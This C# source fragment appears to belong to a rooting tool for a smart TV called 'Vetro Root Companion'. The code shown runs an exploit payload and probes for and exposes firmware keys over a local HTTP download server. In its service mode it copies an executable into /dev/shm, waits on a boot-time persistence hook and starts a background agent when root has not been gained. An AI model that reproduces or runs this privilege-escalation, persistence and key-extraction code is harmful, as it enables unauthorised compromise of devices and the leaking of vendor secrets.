            if (url.Length == 0)
            {
                L.Add(Mark(false, "Download server did not start (" + ClipLine(httpInfo ?? "off", 60) + ")"));
                return;
            }
            L.Add(url + (loopback ? " (this TV only)" : ""));
            L.Add("one download with everything (firmware keys, probes, Vetro diagnostics): " + url + "bundle.zip");
            L.Add("only while this screen is open");
            if (!string.IsNullOrEmpty(keyStatus))
            {
                bool keyOk = keyStatus.StartsWith("KEY_FOUND", StringComparison.Ordinal);
                L.Add(Mark(keyOk, keyOk ? "Firmware key ready - /firmware-key.txt"
                    : "Firmware key " + ClipLine(keyStatus, 60) + " - /firmware-key-full.txt"));
            }
        }
    }
#if !SERVICE
    internal sealed class App : CoreUIApplication
    {
        private static Label uiLabel;

        // The bundle is named after this TV; the variant only exists once a run settled, so this runs twice.
        private static void SetBundleIdentity()
        {
            try { FileServer.SetIdentity(Payload.ReadPrdInfoValue("Version"), Payload.PrdModel(), Payload.VariantName); } catch { }
        }

        protected override void OnCreate()
        {
            base.OnCreate();
            string httpInfo = "HTTP off";
            SetBundleIdentity();
            try { httpInfo = FileServer.Start(); } catch (Exception he) { httpInfo = "HTTP ERR:" + he.GetType().Name; }
            try { File.WriteAllText("/tmp/vetro-http.txt", httpInfo + "\n"); } catch { }
            string report;
            try { report = Payload.Run(); }
            catch (Exception e) { report = "VPPP FATAL " + e.GetType().Name + ": " + e.Message; }
            SetBundleIdentity();
            try { File.WriteAllText("/tmp/vetro-physmap-persist.txt", report); } catch { }
            string saveInfo = "err";
            try { saveInfo = Payload.SaveReportCopies(report); } catch { }
            string keyStatus = "";
            try { keyStatus = FirmwareKeyProbe.Run(); } catch (Exception ke) { keyStatus = "KEY_ERR " + ke.GetType().Name; }
#if RESTORE
            string screen = Payload.ScreenGuide(report, true, httpInfo, keyStatus);
#else
            string screen = Payload.ScreenGuide(report, false, httpInfo, keyStatus);
#endif

            var win = new Window("VetroPhysmapProbe") { Title = "Vetro Root Companion" };
            win.Resize(1280, 720);
            var conformant = new Conformant(win);
            conformant.Show();
            uiLabel = new Label(win)
            {
                Text = screen,
                LineWrapType = WrapType.Word,
                LineWrapWidth = 1220,
                IsEllipsis = false,
            };
            uiLabel.Show();
            conformant.SetContent(uiLabel);
            win.Show();
        }

        private static void Main(string[] args)
        {
            Elementary.Initialize();
            new App().Run(args);
        }
    }
#else
    internal static class SvcProgram
    {
        private static void Main(string[] args)
        {
            string dir = Path.GetDirectoryName(typeof(SvcProgram).Assembly.Location);
            try
            {
                string bin = "/opt/usr/apps/org.vetro.physmap/bin";
                try { File.Copy(Path.Combine(dir, "dotnet1720"), "/dev/shm/vetro-dotnet1720", true); Native.chmod("/dev/shm/vetro-dotnet1720", 493); } catch { }
                try { File.Copy(Path.Combine(dir, "libsystemd-shared-244.so"), "/dev/shm/libsystemd-shared-244.so", true); } catch { }
            }
            catch { }
            Payload.ServiceMode = true;
            try
            {
                string bi;
                bool expectHook = false;
                if ((File.Exists(Persist.HOOK_FILE) || File.Exists(Persist.HOOK)) && File.Exists(Persist.DAEMON) && File.Exists(Persist.HOOK_DAEMON) && File.Exists(Persist.BOOTMARK4))
                {
                    try { expectHook = Persist.HookMarkerValid(File.ReadAllText(Persist.BOOTMARK4)); } catch { }
                }
                if (expectHook)
                {
                    bool markerSeen = false;
                    for (int i = 0; i < 60 && !markerSeen; i++)
                    {
                        if (Persist.BootHookActive(out bi)) markerSeen = true;
                        else Thread.Sleep(1000);
                    }
                    if (markerSeen)
                        for (int j = 0; j < 12 && !Persist.LiveRootDaemon(); j++) Thread.Sleep(1000);
                }
            }
            catch { }
            string report;
            try { report = Payload.Run(); } catch (Exception e) { report = "VPPP SVC FATAL " + e.GetType().Name + ": " + e.Message; }
            try { File.WriteAllText("/opt/usr/home/owner/share/vetro-physmap-svc-report.txt", report); } catch { }
            try { File.WriteAllText("/tmp/vetro-physmap-svc-report.txt", report); } catch { }
            try { Directory.CreateDirectory("/opt/usr/media/vprobe"); File.WriteAllText("/opt/usr/media/vprobe/physmap-svc-report.txt", report); Native.chmod("/opt/usr/media/vprobe/physmap-svc-report.txt", 438); } catch { }
            if (report.IndexOf("ROOT=ALREADY") < 0 && report.IndexOf("ROOT=BOOT-HOOK") < 0 && report.IndexOf("SERVICE-SKIP") < 0 && !Persist.LiveRootDaemon()) { try { Agent.Start(); } catch { } }
            while (true) Thread.Sleep(60000);
        }
    }
#endif
}
